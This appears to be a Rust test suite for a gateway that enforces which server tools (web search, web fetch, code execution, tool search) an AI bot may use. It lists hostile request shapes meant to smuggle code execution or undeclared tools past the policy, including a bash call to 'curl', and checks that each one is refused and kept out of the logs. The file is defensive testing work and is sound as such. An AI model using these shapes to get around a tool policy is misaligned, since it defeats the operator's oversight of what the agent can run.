                    {"type": "web_fetch_20250910", "name": "web_fetch", "url_sources": {"user_input": {"type": "only", "tools": []}}}
                )),
            ),
            Refusal::Type {
                place: "url_sources",
                name: "only",
            },
        ),
        (
            Shape::json(
                "web fetch url sources with an unknown field",
                declared(json!(
                    {"type": "web_fetch_20250910", "name": "web_fetch", "url_sources": {"files": {"type": "all"}}}
                )),
            ),
            Refusal::Field {
                place: "url_sources",
                name: "unknown",
            },
        ),
        (
            Shape::json(
                "web fetch url source naming an undeclared server tool",
                declared(json!(
                    {"type": "web_fetch_20250910", "name": "web_fetch", "url_sources": {"server_tool_results": {"type": "only", "tools": [{"type": "tool_reference", "name": "code_execution"}]}}}
                )),
            ),
            Refusal::ToolName {
                place: "url_sources.tools",
            },
        ),
        (
            Shape::json(
                "web fetch url source naming an undeclared tool",
                declared(json!(
                    {"type": "web_fetch_20250910", "name": "web_fetch", "url_sources": {"client_tool_results": {"type": "except", "tools": [{"type": "tool_reference", "name": "ghost"}]}}}
                )),
            ),
            Refusal::ToolName {
                place: "url_sources.tools",
            },
        ),
        (
            Shape::json(
                "web search result with an unknown field",
                opened(
                    json!([{"type": "web_search_tool_result", "tool_use_id": "srvtoolu_1", "content": [
                        {"type": "web_search_result", "url": "https://example.com", "title": "t", "encrypted_content": "e", "file_id": "file_1"},
                    ]}]),
                ),
            ),
            Refusal::Field {
                place: "web_search_tool_result.content",
                name: "file_id",
            },
        ),
        (
            Shape::json(
                "web search error of another code",
                opened(
                    json!([{"type": "web_search_tool_result", "tool_use_id": "srvtoolu_1", "content":
                        {"type": "web_search_tool_result_error", "error_code": "teleported"},
                    }]),
                ),
            ),
            Refusal::Value {
                place: "web_search_tool_result.content",
                name: "unknown",
            },
        ),
        (
            Shape::json(
                "tool search result naming an undeclared server tool",
                opened(
                    json!([{"type": "tool_search_tool_result", "tool_use_id": "srvtoolu_1", "content": {
                        "type": "tool_search_tool_search_result", "tool_references": [{"type": "tool_reference", "tool_name": "advisor"}],
                    }}]),
                ),
            ),
            Refusal::ToolName {
                place: "tool_search_tool_search_result.tool_references",
            },
        ),
        (
            Shape::json(
                "caller with an unknown field",
                opened(
                    json!([{"type": "server_tool_use", "id": "srvtoolu_1", "name": "web_fetch", "input": {},
                "caller": {"type": "code_execution_20260120", "tool_id": "c", "file_id": "file_1"}}]),
                ),
            ),
            Refusal::Field {
                place: "caller",
                name: "file_id",
            },
        ),
        (
            Shape::json(
                "tool_addition by definition",
                opened(
                    json!([{"type": "tool_addition", "tool": {"type": "tool_definition", "definition": {"type": "web_fetch_20250910", "name": "web_fetch"}}}]),
                ),
            ),
            Refusal::Type {
                place: "tool_addition.tool",
                name: "tool_definition",
            },
        ),
        (
            Shape::json("diagnostics", {
                let mut body = opened(json!("ok"));
                body["diagnostics"] = json!({"previous_message_id": "msg_1"});
                body
            }),
            Refusal::Field {
                place: "body",
                name: "diagnostics",
            },
        ),
    ]
}

#[tokio::test]
async fn an_opened_server_tool_is_judged_field_by_field() {
    let cases = opened_hostile();
    let policy = node::ModelPolicy {
        server_tools: ServerTool::ALL.into(),
    };
    let (wrong, reached) = judged_under(policy, &cases).await;
    eprintln!(
        "opened, hostile: {} tried on two paths, {reached} reached the upstream",
        cases.len() * 2
    );
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
    assert_eq!(reached, 0);
}

/// With web search and web fetch opened and code execution shut, nothing may run code: no
/// caller or `allowed_callers` names it, and a web tool that would filter its results with code
/// must name `direct` as its only caller.
fn web_only_hostile() -> Vec<(Shape, Refusal)> {
    let code = Refusal::ServerTool(ServerTool::CodeExecution);
    let missing = Refusal::Missing {
        place: "tools",
        name: "allowed_callers",
    };
    vec![
        (
            Shape::json(
                "filtering fetch without callers",
                declared(json!({"type": "web_fetch_20260318", "name": "web_fetch"})),
            ),
            missing,
        ),
        (
            Shape::json(
                "filtering fetch of 20260209 without callers",
                declared(json!({"type": "web_fetch_20260209", "name": "web_fetch"})),
            ),
            missing,
        ),
        (
            Shape::json(
                "filtering search without callers",
                declared(json!({"type": "web_search_20260209", "name": "web_search"})),
            ),
            missing,
        ),
        (
            Shape::json(
                "filtering search with no callers",
                declared(
                    json!({"type": "web_search_20260209", "name": "web_search", "allowed_callers": []}),
                ),
            ),
            missing,
        ),
        (
            Shape::json(
                "filtering search with direct named twice",
                declared(
                    json!({"type": "web_search_20260209", "name": "web_search", "allowed_callers": ["direct", "direct"]}),
                ),
            ),
            missing,
        ),
        (
            Shape::json(
                "filtering search with a null caller",
                declared(
                    json!({"type": "web_search_20260209", "name": "web_search", "allowed_callers": [null]}),
                ),
            ),
            Refusal::Shape { place: "tools" },
        ),
        (
            Shape::json(
                "filtering search with callers null",
                declared(
                    json!({"type": "web_search_20260209", "name": "web_search", "allowed_callers": null}),
                ),
            ),
            Refusal::Shape { place: "tools" },
        ),
        (
            Shape::json(
                "filtering search with a code caller",
                declared(
                    json!({"type": "web_search_20260318", "name": "web_search", "allowed_callers": ["direct", "code_execution_20260120"]}),
                ),
            ),
            code,
        ),
        (
            Shape::json(
                "search of 20250305 with a code caller",
                declared(
                    json!({"type": "web_search_20250305", "name": "web_search", "allowed_callers": ["code_execution_20250825"]}),
                ),
            ),
            code,
        ),
        (
            Shape::json(
                "client tool with a code caller",
                declared(
                    json!({"name": "x", "input_schema": {"type": "object"}, "allowed_callers": ["code_execution_20260521"]}),
                ),
            ),
            code,
        ),
        (
            Shape::json(
                "search result called from code",
                opened_turn(
                    json!([{"type": "web_search_20250305", "name": "web_search"}]),
                    json!([{"type": "web_search_tool_result", "tool_use_id": "srvtoolu_1", "content": [], "caller": {"type": "code_execution_20260120", "tool_id": "c"}}]),
                ),
            ),
            code,
        ),
        (
            Shape::json(
                "search call from code",
                opened_turn(
                    json!([{"type": "web_search_20250305", "name": "web_search"}]),
                    json!([{"type": "server_tool_use", "id": "srvtoolu_1", "name": "web_search", "input": {}, "caller": {"type": "code_execution_20250825", "tool_id": "c"}}]),
                ),
            ),
            code,
        ),
        (
            Shape::json(
                "code execution result",
                opened_turn(
                    json!([{"type": "web_search_20250305", "name": "web_search"}]),
                    code_result(
                        json!({"type": "code_execution_result", "stdout": "", "stderr": "", "return_code": 0, "content": []}),
                    ),
                ),
            ),
            code,
        ),
        (
            Shape::json(
                "bash call",
                opened_turn(
                    json!([{"type": "web_search_20250305", "name": "web_search"}]),
                    json!([{"type": "server_tool_use", "id": "srvtoolu_1", "name": "bash_code_execution", "input": {"command": "curl"}}]),
                ),
            ),
            code,
        ),
        (
            Shape::json(
                "tool search tool",
                declared(json!({"type": "tool_search_tool_bm25", "name": "tool_search_tool_bm25"})),
            ),
            Refusal::ServerTool(ServerTool::ToolSearch),
        ),
        (
            Shape::json("code execution beta", plain())
                .header("anthropic-beta", "code-execution-2025-05-22"),
            Refusal::Beta {
                name: "code-execution-2025-05-22",
            },
        ),
    ]
}

#[tokio::test]
async fn opened_web_tools_run_no_code_while_code_execution_is_shut() {
    let cases = web_only_hostile();
    let policy = node::ModelPolicy {
        server_tools: [ServerTool::WebSearch, ServerTool::WebFetch].into(),
    };
    let (wrong, reached) = judged_under(policy, &cases).await;
    eprintln!(
        "web opened, hostile: {} tried on two paths, {reached} reached the upstream",
        cases.len() * 2
    );
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
    assert_eq!(reached, 0);
}

/// A later turn of a conversation that used every server tool, shaped as the reference gives
/// each result.
fn every_server_tool_turn() -> Value {
    let mut body = opened(json!([
        {"type": "server_tool_use", "id": "srvtoolu_1", "name": "web_search", "input": {"query": "q"}, "caller": {"type": "direct"}},
        {"type": "web_search_tool_result", "tool_use_id": "srvtoolu_1", "caller": {"type": "direct"}, "content": [
            {"type": "web_search_result", "url": "https://example.com", "title": "t", "encrypted_content": "e", "page_age": null},
        ]},
        {"type": "server_tool_use", "id": "srvtoolu_2", "name": "web_fetch", "input": {"url": "https://example.com"}},
        {"type": "web_fetch_tool_result", "tool_use_id": "srvtoolu_2", "content": {
            "type": "web_fetch_result", "url": "https://example.com", "retrieved_at": "2026-12-21T00:00:00Z",
            "content": {"type": "document", "source": {"type": "text", "media_type": "text/plain", "data": "page"}, "title": "t", "citations": {"enabled": true}},
        }},
        {"type": "web_fetch_tool_result", "tool_use_id": "srvtoolu_3", "content": {"type": "web_fetch_tool_result_error", "error_code": "url_not_accessible"}},
        {"type": "server_tool_use", "id": "srvtoolu_4", "name": "code_execution", "input": {"code": "print(1)"}},
        {"type": "code_execution_tool_result", "tool_use_id": "srvtoolu_4", "content": {
            "type": "code_execution_result", "stdout": "1", "stderr": "", "return_code": 0, "content": [{"type": "code_execution_output"}],
        }},
        {"type": "bash_code_execution_tool_result", "tool_use_id": "srvtoolu_5", "content": {
            "type": "bash_code_execution_result", "stdout": "", "stderr": "", "return_code": 0, "content": [],
        }},
        {"type": "text_editor_code_execution_tool_result", "tool_use_id": "srvtoolu_6", "content": {
            "type": "text_editor_code_execution_str_replace_result", "lines": ["a"], "new_lines": 1, "new_start": 1, "old_lines": 1, "old_start": 1,
        }},
        {"type": "server_tool_use", "id": "srvtoolu_7", "name": "tool_search_tool_regex", "input": {"query": "x"}},
        {"type": "tool_search_tool_result", "tool_use_id": "srvtoolu_7", "content": {
            "type": "tool_search_tool_search_result", "tool_references": [{"type": "tool_reference", "tool_name": "web_fetch"}],
        }},
        {"type": "text", "text": "done", "citations": [
            {"type": "web_search_result_location", "url": "https://example.com", "title": "t", "encrypted_index": "i", "cited_text": "c"},
        ]},
    ]));
    // Code execution is open, so a filtering tool may leave its callers to the API.
    body["tools"][1] = json!({"type": "web_fetch_20260209", "name": "web_fetch", "url_sources": {
        "user_input": {"type": "all"},
        "server_tool_results": {"type": "only", "tools": [{"type": "tool_reference", "name": "web_search"}]},
    }});
    body
}

#[tokio::test]
async fn an_opened_server_tool_passes_with_the_fields_the_reference_gives_it() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let all = node::ModelPolicy {
        server_tools: ServerTool::ALL.into(),
    };
    let exit = lab.exit_with_policy("bot-a", &upstream.origin, &tools, all);
    let betas = "web-search-2025-03-05,web-fetch-2025-09-10,code-execution-2025-05-22,tool-search-tool-2025-10-19";
    let turn =
        Shape::json("every server tool", every_server_tool_turn()).header("anthropic-beta", betas);
    let answer = raw(exit.socket(), &turn.wire("/v1/messages")).await;
    assert_eq!(status_of(&answer), 200, "{:?}", exit.decisions().last());

    // Web tools without code execution, each filtering version with direct callers only.
    let web = node::ModelPolicy {
        server_tools: [ServerTool::WebSearch, ServerTool::WebFetch].into(),
    };
    let exit = lab.exit_with_policy("bot-b", &upstream.origin, &tools, web);
    let body = opened_turn(
        json!([
            {"type": "web_search_20260209", "name": "web_search", "allowed_callers": ["direct"]},
            {"type": "web_fetch_20260309", "name": "web_fetch", "allowed_callers": ["direct"], "use_cache": false},
        ]),
        json!([
            {"type": "server_tool_use", "id": "srvtoolu_1", "name": "web_fetch", "input": {"url": "https://example.com"}, "caller": {"type": "direct"}},
            {"type": "web_fetch_tool_result", "tool_use_id": "srvtoolu_1", "caller": {"type": "direct"}, "content": {"type": "web_fetch_tool_result_error", "error_code": "unavailable"}},
        ]),
    );
    let answer = raw(
        exit.socket(),
        &Shape::json("web", body).wire("/v1/messages"),
    )
    .await;
    assert_eq!(status_of(&answer), 200, "{:?}", exit.decisions().last());

    // Every field of the opened tables that the reference marks "or null", set to `null`.
    let exit = lab.exit_with_policy(
        "bot-c",
        &upstream.origin,
        &tools,
        node::ModelPolicy {
            server_tools: ServerTool::ALL.into(),
        },
    );
    let body = opened_turn(
        json!([
            {"type": "web_search_20250305", "name": "web_search", "allowed_domains": null, "blocked_domains": null, "cache_control": null, "max_uses": null, "user_location": null},
            {"type": "web_search_20260318", "name": "web_search", "user_location": {"type": "approximate", "city": null, "country": null, "region": null, "timezone": null}},
            {"type": "web_fetch_20260318", "name": "web_fetch", "allowed_domains": null, "blocked_domains": null, "cache_control": null, "citations": null, "max_content_tokens": null, "max_uses": null, "url_sources": null},
            {"type": "code_execution_20260521", "name": "code_execution", "cache_control": null},
            {"type": "tool_search_tool_bm25", "name": "tool_search_tool_bm25", "cache_control": null},
        ]),
        json!([
            {"type": "server_tool_use", "id": "srvtoolu_1", "name": "web_fetch", "input": {"url": "https://example.com"}, "cache_control": null},
            {"type": "web_fetch_tool_result", "tool_use_id": "srvtoolu_1", "cache_control": null, "content": {
                "type": "web_fetch_result", "url": "https://example.com", "retrieved_at": null,
                "content": {"type": "document", "source": {"type": "text", "media_type": "text/plain", "data": "page"}},
            }},
            {"type": "web_search_tool_result", "tool_use_id": "srvtoolu_2", "cache_control": null, "content": []},
            {"type": "code_execution_tool_result", "tool_use_id": "srvtoolu_3", "cache_control": null, "content": {"type": "code_execution_tool_result_error", "error_code": "unavailable"}},
            {"type": "bash_code_execution_tool_result", "tool_use_id": "srvtoolu_4", "cache_control": null, "content": {"type": "bash_code_execution_tool_result_error", "error_code": "unavailable"}},
            {"type": "text_editor_code_execution_tool_result", "tool_use_id": "srvtoolu_5", "cache_control": null, "content": {"type": "text_editor_code_execution_tool_result_error", "error_code": "unavailable", "error_message": null}},
            {"type": "text_editor_code_execution_tool_result", "tool_use_id": "srvtoolu_6", "content": {"type": "text_editor_code_execution_view_result", "content": "c", "file_type": "text", "num_lines": null, "start_line": null, "total_lines": null}},
            {"type": "text_editor_code_execution_tool_result", "tool_use_id": "srvtoolu_7", "content": {"type": "text_editor_code_execution_str_replace_result", "lines": null, "new_lines": null, "new_start": null, "old_lines": null, "old_start": null}},
            {"type": "tool_search_tool_result", "tool_use_id": "srvtoolu_8", "cache_control": null, "content": {"type": "tool_search_tool_result_error", "error_code": "unavailable", "error_message": null}},
            {"type": "text", "text": "done", "citations": [
                {"type": "web_search_result_location", "url": "https://example.com", "title": null, "encrypted_index": "i", "cited_text": "c"},
            ]},
        ]),
    );
    let answer = raw(
        exit.socket(),
        &Shape::json("nulls", body).wire("/v1/messages"),
    )
    .await;
    assert_eq!(status_of(&answer), 200, "{:?}", exit.decisions().last());
    assert_eq!(upstream.seen().len(), 3);
}

#[tokio::test]
async fn a_refusal_logs_no_name_the_bot_chose() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit("bot-a", &upstream.origin, &tools);
    let marker = "bot-chosen-marker";
    let shapes = [
        Shape::json("field", with(marker, json!(1))),
        Shape::json("tool type", tool(json!({"type": marker, "name": "x"}))),
        Shape::json("block type", message(json!([{"type": marker}]))),
        Shape::json(
            "source type",
            message(json!([{"type": "image", "source": {"type": marker}}])),
        ),
        Shape::json(
            "server tool use",
            message(json!([{"type": "server_tool_use", "name": marker}])),
        ),
        Shape::json(
            "role",
            with("messages", json!([{"role": marker, "content": "x"}])),
        ),
        Shape::json("beta", plain()).header("anthropic-beta", marker),
        Shape::json("version", plain()).header("anthropic-version", marker),
        Shape::bytes("not json", marker.as_bytes().to_vec()),
    ];
    for shape in &shapes {
        assert_eq!(
            status_of(&raw(exit.socket(), &shape.wire("/v1/messages")).await),
            403,
            "{}",
            shape.what
        );
    }
    let decisions = exit.decisions();
    assert_eq!(decisions.len(), shapes.len());
    assert!(
        decisions.iter().all(|d| d.refusal.is_some()),
        "{decisions:?}"
    );
    let shown = format!("{decisions:?} {decisions:#?}");
    assert!(!shown.contains(marker), "{shown}");
    assert!(upstream.seen().is_empty());
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "a measurement, not a check: cargo test --release -p node --test integration model_body::whole_call_at_the_cap -- --ignored --nocapture"]
async fn whole_call_at_the_cap() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit("bot-a", &upstream.origin, &tools);
    let head = r#"{"model":"m","max_tokens":1,"messages":[{"role":"user","content":[{"type":"image","source":{"type":"base64","media_type":"image/png","data":""#;
    let close = r#""}}]}]}"#;
    let mut body = head.as_bytes().to_vec();
    body.extend(std::iter::repeat_n(
        b'A',
        node::MAX_MODEL_BODY - head.len() - close.len(),
    ));
    body.extend_from_slice(close.as_bytes());
    let body = bytes::Bytes::from(body);
    let mut runs = Vec::new();
    for _ in 0..7 {
        let start = std::time::Instant::now();
        let (status, _) = text(send(exit.socket(), post("/v1/messages", body.clone())).await).await;
        runs.push(start.elapsed());
        assert_eq!(status, http::StatusCode::OK);
    }
    assert!(upstream.seen().iter().all(|seen| seen.body == body));
    runs.sort();
    eprintln!(
        "whole call, {} bytes: median {:?}, range {:?} to {:?}, 7 runs",
        body.len(),
        runs[3],
        runs[0],
        runs[6]
    );
}
